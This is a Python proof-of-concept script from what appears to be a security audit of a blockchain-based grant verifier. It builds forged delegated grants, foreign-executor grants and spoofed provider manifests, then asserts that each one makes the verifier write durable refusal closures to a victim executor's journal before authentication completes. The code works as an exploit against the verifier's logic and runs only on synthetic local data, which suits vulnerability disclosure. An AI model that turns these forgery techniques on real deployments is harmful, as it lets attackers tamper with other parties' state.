#!/usr/bin/env python3
"""
PoC for H-S5-03 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
Universal authenticate-before-write (`SPEC-06 §6`) bypasses in `admit_and_reserve` AND
`verify_session_open`:
  Vector A (Step 5.5 forged depth-2 leaf_grant): `_backing_grant_preauth_ok` (L16759-16818)
    never checks `leaf_grant`'s delegate signature or `leaf_gp.parent.grant_id == root_gid`.
    Pairing ANY public on-chain `root_grant` with a forged `leaf_grant` naming `victim_executor`
    and an attacker's spent `sets.auth` seal writes a durable `SEAL_SPENT` closure to victim's
    `FencedJournal` and advances the external CAS witness BEFORE Step 7/9!
  Vector B (Foreign-executor grant at Step 7/8/9): `_verify_backing_grant_chain` defers
    `leaf_gp.executor == executor_cfg` until Step 10c (L18622), so a grant targeting FOREIGN
    `Executor_A` writes durable closures (`CRED_ISSUER_CLOSED`/`NAME_ROLE_CHANGED` at Step 7,
    contract `SEAL_SPENT` at Step 8, `GRANT_ROW_STOPPED` at Step 9) to `Executor_B`'s journal!
  Vector C (Step 10c spoofed `executor_ref` provider name at L18659): An `executor_ref` grant
    whose holder manifest lists `provider.name == victim_executor_name` with fake registration &
    owner_policy writes `SEAL_SPENT` to victim's journal BEFORE Step 10d verifies the provider!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-03:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-03:{lbl}".encode("utf-8")).hex()


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    ver = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "bearer-sessions"},
    )

    tip_h = 750000
    now = 1770000000
    blks = {_h32(f"blk-{h}"): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("fund")
    fund_txid = _h32("fund-tx")

    # Victim executor (Executor_B) and unrelated foreign executor (Executor_A)
    k_vic_own = _kp("vic-own")
    k_vic_rcpt = _kp("vic-rcpt")
    k_for_rcpt = _kp("foreign-rcpt")
    ecfg_victim = {
        "name": "id/victim-exec",
        "key": k_vic_rcpt["xonly"],
        "pin": {"name": "id/victim-exec", "owner_policy": k_vic_own["owner_pol"], "registration": {"txid": _h32("vic-reg"), "vout": 0}},
    }

    # Public unrelated user id/alice who issued a legitimate non-delegable grant for FOREIGN id/foreign-exec
    k_alice_own = _kp("alice-own")
    k_alice_gr = _kp("alice-grant")
    k_alice_seal = _kp("alice-seal")
    alice_reg = {"txid": _h32("alice-reg"), "vout": 0}
    alice_pin = {"name": "id/alice", "owner_policy": k_alice_own["owner_pol"], "registration": alice_reg}

    # Attacker's own cheap Namecoin identity id/att with a spent sets.auth seal
    k_att_own = _kp("att-own")
    k_att_gr = _kp("att-grant")
    k_att_auth = _kp("att-auth")
    k_att_aseal = _kp("att-auth-seal")
    k_fake_del = _kp("fake-del")
    att_reg = {"txid": _h32("att-reg"), "vout": 0}
    att_pin = {"name": "id/att", "owner_policy": k_att_own["owner_pol"], "registration": att_reg}

    att_aseal_txid = _h32("att-aseal-tx")
    att_aseal_spend_txid = _h32("att-aseal-spend")
    auth_entry = {
        "key": k_att_auth["xonly"],
        "label": "att-dev",
        "network": "main",
        "owner": "id/att",
        "salt": _h32("auth-salt"),
        "seal": {"script_policy": k_att_aseal["owner_pol"], "txid": att_aseal_txid, "vout": 0},
        "type": "seallink-auth-entry/1",
    }
    auth_root, auth_proofs = sl.build_salted_set_merkle([auth_entry], depth=16, mask_seed=bytes.fromhex(_h32("mask-a")))
    auth_head = {
        "merkle_root": auth_root,
        "network": "main",
        "owner": "id/att",
        "seq": 1,
        "set_kind": "auth",
        "type": "seallink-set-head/1",
    }
    att_man = {
        "network": "main",
        "owner": "id/att",
        "providers": [
            {
                "label": "primary",
                "provider": {
                    "name": "id/victim-exec",  # Spoofed name with fake registration/owner_policy for Vector C!
                    "owner_policy": k_att_own["owner_pol"],
                    "registration": {"txid": _h32("fake-vic-reg"), "vout": 0},
                },
                "service_type": "mail",
            }
        ],
        "seq": 1,
        "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(auth_head)}},
        "type": "seallink-manifest/1",
    }
    att_man_sha = sl.content_addr(att_man)
    att_auth_proof = {
        "entry": auth_entry,
        "head": auth_head,
        "proof": auth_proofs[sl.signing_digest(auth_entry).hex()],
    }

    # Attacker's second identity id/att2 with a rotated link.grant (for Vector B Step 7) and spent revocable seal (for Vector C)
    k_att2_own = _kp("att2-own")
    k_att2_gr_old = _kp("att2-gr-old")
    k_att2_gr_new = _kp("att2-gr-new")
    att2_reg = {"txid": _h32("att2-reg"), "vout": 0}
    att2_pin = {"name": "id/att2", "owner_policy": k_att2_own["owner_pol"], "registration": att2_reg}

    # Spent UTXO for Vector C (executor_ref spoofed provider name)
    vc_seal_txid = _h32("vc-seal-tx")
    vc_seal_spend_txid = _h32("vc-seal-spend")
    vc_anc_txid = _h32("vc-anc-tx")

    # Build histories
    alice_hist = make_name_history(
        "id/alice", alice_reg, k_alice_own["owner_pol"],
        {"link": {"grant": k_alice_gr["xonly"]}},
        first_height=tip_h - 2000, update_height=tip_h - 1000,
    )
    att_hist = make_name_history(
        "id/att", att_reg, k_att_own["owner_pol"],
        {"link": {"grant": k_att_gr["xonly"]}, "m": {"h": att_man_sha, "s": 1}},
        first_height=tip_h - 2000, update_height=tip_h - 1000,
    )
    att2_hist = make_name_history(
        "id/att2", att2_reg, k_att2_own["owner_pol"],
        {"link": {"grant": k_att2_gr_old["xonly"]}},
        first_height=tip_h - 2000, update_height=tip_h - 1500,
        extra_updates=[{"confirmed_height": tip_h - 500, "txid": _h32("att2-rot-tx"), "value": {"link": {"grant": k_att2_gr_new["xonly"]}}}],
    )
    for hist in (alice_hist, att_hist, att2_hist):
        for u in hist["updates"]:
            u["block_hash"] = _h32(f"blk-{u['confirmed_height']}")
            u["block_time"] = btimes[str(u["confirmed_height"])]

    # Public non-delegable root grant from id/alice for FOREIGN id/foreign-exec
    public_root_gp: dict[str, Any] = {
        "capabilities": [{"action": "mail/read", "quotas": [{"kind": "seallink/count", "max": "5", "resource": "mailbox:id/alice:primary", "unit": "messages", "window": "term"}], "target": "mailbox:id/alice:primary", "where": {}}],
        "executor": {"key": k_for_rcpt["xonly"], "name": "id/foreign-exec"},
        "genesis": GENESIS,
        "issuer": {**alice_pin, "role_policy": {"m": 1, "pks": [k_alice_gr["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 5,
        "recent_block": _h32(f"blk-{tip_h - 10}"),
        "recipient": {"key": _kp("some-bob")["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_alice_seal["owner_pol"], "txid": _h32("alice-seal-tx"), "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    public_root_env = sl.sign_envelope(public_root_gp, [k_alice_gr["sk"]])
    public_root_gid = sl.object_id(public_root_gp)

    # Completely FORGED depth-2 leaf_grant signed by attacker's random k_fake_del, naming victim executor & recipient=id/att!
    forged_leaf_gp: dict[str, Any] = {
        "capabilities": [{"action": "mail/read", "quotas": [{"kind": "seallink/count", "max": "5", "resource": "mailbox:id/alice:primary", "unit": "messages", "window": "term"}], "target": "mailbox:id/alice:primary", "where": {}}],
        "executor": {"key": k_vic_rcpt["xonly"], "name": "id/victim-exec"},
        "genesis": GENESIS,
        "network": "main",
        "not_after_height": tip_h + 500,
        "not_before_height": tip_h - 5,
        "parent": {"grant_id": public_root_gid, "ordinal": 1},
        "recent_block": _h32(f"blk-{tip_h - 10}"),
        "recipient": {"mode": "name", **att_pin},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_fake_del["owner_pol"], "txid": _h32("fake-leaf-seal"), "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    forged_leaf_env = sl.sign_envelope(forged_leaf_gp, [k_fake_del["sk"]])
    forged_leaf_gid = sl.object_id(forged_leaf_gp)

    # Vector C grant: executor_ref issued by id/att pointing to spoofed provider.name == id/victim-exec, spent seal
    vc_gp: dict[str, Any] = {
        "capabilities": [
            {
                "action": "mail/read",
                "target": "mailbox:id/att:primary",
                "where": {},
            }
        ],
        "executor_ref": {"label": "primary", "provider_of": "id/att", "service_type": "mail"},
        "genesis": GENESIS,
        "issuer": {**att_pin, "role_policy": {"m": 1, "pks": [k_att_gr["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 5,
        "recent_block": _h32(f"blk-{tip_h - 10}"),
        "recipient": {"key": k_att_auth["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_att_aseal["owner_pol"], "txid": vc_seal_txid, "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    vc_env = sl.sign_envelope(vc_gp, [k_att_gr["sk"]])
    vc_gid = sl.object_id(vc_gp)
    vc_iss_commit = sl.signing_digest(
        {"genesis": GENESIS, "grant_content_addr": sl.content_addr(vc_env), "grant_id": vc_gid, "type": "seallink-issuance/1"}
    ).hex()

    ch_dict = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _h32(f"blk-{tip_h}"),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
            "end": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {"id/alice": alice_hist, "id/att": att_hist, "id/att2": att2_hist},
        "txs": {
            fund_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2500}"),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}},
            },
            att_aseal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 50}"),
                "block_time": btimes[str(tip_h - 50)],
                "confirmed_height": tip_h - 50,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_att_aseal["spk"], "value_sat": 1000, "spent_by_txid": att_aseal_spend_txid}},
            },
            att_aseal_spend_txid: {
                "block_hash": _h32(f"blk-{tip_h - 10}"),
                "block_time": btimes[str(tip_h - 10)],
                "confirmed_height": tip_h - 10,
                "inputs": [make_segwit_input(att_aseal_txid, 0, witness_extra=[k_att_aseal["pk33"]], prevout_script_pubkey_hex=k_att_aseal["spk"])],
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 900}},
            },
            vc_seal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 8}"),
                "block_time": btimes[str(tip_h - 8)],
                "confirmed_height": tip_h - 8,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": k_att_aseal["spk"], "value_sat": 1000, "spent_by_txid": vc_seal_spend_txid},
                    "1": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000},
                },
            },
            vc_anc_txid: {
                "block_hash": _h32(f"blk-{tip_h - 6}"),
                "block_time": btimes[str(tip_h - 6)],
                "confirmed_height": tip_h - 6,
                "inputs": [make_segwit_input(vc_seal_txid, 1, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, vc_iss_commit).hex(), "value_sat": 0}},
            },
            vc_seal_spend_txid: {
                "block_hash": _h32(f"blk-{tip_h - 3}"),
                "block_time": btimes[str(tip_h - 3)],
                "confirmed_height": tip_h - 3,
                "inputs": [make_segwit_input(vc_seal_txid, 0, witness_extra=[k_att_aseal["pk33"]], prevout_script_pubkey_hex=k_att_aseal["spk"])],
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 900}},
            },
        },
    }
    ch = ChainView(ch_dict)

    # --- VECTOR A: Forged depth-2 leaf_grant writes SEAL_SPENT at Step 5.5 in BOTH admit_and_reserve & verify_session_open! ---
    cas_va: dict[str, Any] = {}
    j_va = FencedJournal(_h32("j-va"), external_witness=cas_va, chain_scope=("main", GENESIS))
    inv_va_p = {
        "action": "mail/read",
        "arguments": {"folder": "inbox", "message_id": "m1"},
        "executor": {"key": k_vic_rcpt["xonly"], "name": "id/victim-exec"},
        "exp": now + 300,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "1" * 64,
        "proof_path": [
            {"grant_id": public_root_gid, "issuance_txid": _h32("unused-root-anc")},
            {"grant_id": forged_leaf_gid, "issuance_txid": _h32("unused-leaf-anc")},
        ],
        "target": "mailbox:id/alice:primary",
        "type": "seallink-invocation/1",
    }
    r_va = ver.admit_and_reserve(
        sl.sign_envelope(inv_va_p, [k_att_auth["sk"]]),
        {"grants": [public_root_env, forged_leaf_env], "recipient_manifest": att_man, "recipient_auth_proof": att_auth_proof},
        ch, j_va, ecfg_victim,
    )
    assert r_va.verdict == "REFUSE" and r_va.refusal_code == "SEAL_SPENT", f"unexpected Vector A result: {r_va}"
    assert j_va.pos == 1 and cas_va["pos"] == 1 and j_va.entries[-1]["kind"] == "closure", (
        f"Expected forged depth-2 leaf_grant to mutate victim journal & CAS at Step 5.5, got pos={j_va.pos}"
    )

    # Same Vector A on verify_session_open!
    cas_va_so: dict[str, Any] = {}
    j_va_so = FencedJournal(_h32("j-va-so"), external_witness=cas_va_so, chain_scope=("main", GENESIS))
    so_va_p = {
        "executor": {"key": k_vic_rcpt["xonly"], "name": "id/victim-exec"},
        "exp": now + 300,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "2" * 64,
        "op": "open",
        "proof_path": [
            {"grant_id": public_root_gid, "issuance_txid": _h32("unused-root-anc")},
            {"grant_id": forged_leaf_gid, "issuance_txid": _h32("unused-leaf-anc")},
        ],
        "quotas": [{"kind": "seallink/count", "max": "5", "resource": "mailbox:id/alice:primary", "unit": "messages", "window": "term"}],
        "slot_binding": _h32("sb-va"),
        "type": "seallink-session-open/1",
    }
    r_va_so = ver.verify_session_open(
        sl.sign_envelope(so_va_p, [k_att_auth["sk"]]),
        {"grants": [public_root_env, forged_leaf_env], "recipient_manifest": att_man, "recipient_auth_proof": att_auth_proof},
        ch, j_va_so, ecfg_victim,
    )
    assert r_va_so.verdict == "REFUSE" and r_va_so.refusal_code == "SEAL_SPENT"
    assert j_va_so.pos == 1 and cas_va_so["pos"] == 1, "verify_session_open mutated victim journal on forged depth-2 leaf!"

    # --- VECTOR B: Foreign-executor grant (executor == id/foreign-exec != id/victim-exec) writes NAME_ROLE_CHANGED at Step 7! ---
    foreign_gp: dict[str, Any] = {
        "capabilities": [{"action": "mail/read", "quotas": [{"kind": "seallink/count", "max": "5", "resource": "mailbox:id/att2:primary", "unit": "messages", "window": "term"}], "target": "mailbox:id/att2:primary", "where": {}}],
        "executor": {"key": k_for_rcpt["xonly"], "name": "id/foreign-exec"},  # FOREIGN executor!
        "genesis": GENESIS,
        "issuer": {**att2_pin, "role_policy": {"m": 1, "pks": [k_att2_gr_old["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 1000,
        "recent_block": _h32(f"blk-{tip_h - 1200}"),  # signed before rotation at tip_h - 500
        "recipient": {"key": k_att_auth["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_att_aseal["owner_pol"], "txid": _h32("unused-s"), "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    foreign_env = sl.sign_envelope(foreign_gp, [k_att2_gr_old["sk"]])
    foreign_gid = sl.object_id(foreign_gp)
    cas_vb: dict[str, Any] = {}
    j_vb = FencedJournal(_h32("j-vb"), external_witness=cas_vb, chain_scope=("main", GENESIS))
    inv_vb_p = {
        "action": "mail/read",
        "arguments": {"folder": "inbox", "message_id": "m1"},
        "executor": {"key": k_vic_rcpt["xonly"], "name": "id/victim-exec"},
        "exp": now + 300,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "3" * 64,
        "proof_path": [{"grant_id": foreign_gid, "issuance_txid": _h32("unused-for-anc")}],
        "target": "mailbox:id/att2:primary",
        "type": "seallink-invocation/1",
    }
    r_vb = ver.admit_and_reserve(sl.sign_envelope(inv_vb_p, [k_att_auth["sk"]]), {"grants": [foreign_env]}, ch, j_vb, ecfg_victim)
    assert r_vb.verdict == "REFUSE" and r_vb.refusal_code == "NAME_ROLE_CHANGED", f"unexpected Vector B result: {r_vb}"
    assert j_vb.pos == 1 and cas_vb["pos"] == 1 and j_vb.entries[-1]["body"]["cause"] == "NAME_ROLE_CHANGED", (
        f"Expected foreign-executor grant to write NAME_ROLE_CHANGED closure to victim journal at Step 7, got pos={j_vb.pos}"
    )

    # --- VECTOR C: Spoofed executor_ref provider name (fake reg/owner_policy) writes SEAL_SPENT at Step 10c L18659! ---
    cas_vc: dict[str, Any] = {}
    j_vc = FencedJournal(_h32("j-vc"), external_witness=cas_vc, chain_scope=("main", GENESIS))
    inv_vc_p = {
        "action": "mail/read",
        "arguments": {"folder": "inbox", "message_id": "m1"},
        "executor": {"key": k_vic_rcpt["xonly"], "name": "id/victim-exec"},
        "exp": now + 300,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "4" * 64,
        "proof_path": [{"grant_id": vc_gid, "issuance_txid": vc_anc_txid}],
        "target": "mailbox:id/att:primary",
        "type": "seallink-invocation/1",
    }
    r_vc = ver.admit_and_reserve(
        sl.sign_envelope(inv_vc_p, [k_att_auth["sk"]]),
        {"grants": [vc_env], "manifests": {"id/att": att_man}},
        ch, j_vc, ecfg_victim,
    )
    assert r_vc.verdict == "REFUSE" and r_vc.refusal_code == "SEAL_SPENT", f"unexpected Vector C result: {r_vc}"
    assert j_vc.pos == 1 and cas_vc["pos"] == 1 and j_vc.entries[-1]["body"]["cause"] == "SEAL_SPENT", (
        f"Expected spoofed executor_ref provider name to write SEAL_SPENT at Step 10c L18659, got pos={j_vc.pos}"
    )

    # --- NEGATIVE CONTROL: Completely forged depth-1 root grant DOES write 0 entries at Step 5.5 (F-27 works on depth-1) ---
    forged_d1_gp = copy.deepcopy(public_root_gp)
    forged_d1_gp["executor"] = {"key": k_vic_rcpt["xonly"], "name": "id/victim-exec"}
    forged_d1_gp["recipient"] = {"mode": "name", **att_pin}
    forged_d1_env = sl.sign_envelope(forged_d1_gp, [k_fake_del["sk"]])  # forged root issuer sig
    forged_d1_gid = sl.object_id(forged_d1_gp)
    cas_nc: dict[str, Any] = {}
    j_nc = FencedJournal(_h32("j-nc"), external_witness=cas_nc, chain_scope=("main", GENESIS))
    r_nc = ver.admit_and_reserve(
        sl.sign_envelope({**inv_va_p, "nonce": "5" * 64, "proof_path": [{"grant_id": forged_d1_gid, "issuance_txid": _h32("u")}]}, [k_att_auth["sk"]]),
        {"grants": [forged_d1_env], "recipient_manifest": att_man, "recipient_auth_proof": att_auth_proof},
        ch, j_nc, ecfg_victim,
    )
    assert r_nc.verdict == "REFUSE" and r_nc.refusal_code == "SEAL_SPENT"
    assert j_nc.pos == 0 and cas_nc["pos"] == 0, "Negative control: depth-1 forged root grant must write 0 entries"

    print("PASS H-S5-03 (Class I, HIGH): Forged depth-2 leaf_grant (Step 5.5), foreign-executor grant (Step 7), and spoofed executor_ref provider name (Step 10c) all write closures to victim FencedJournal & CAS.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
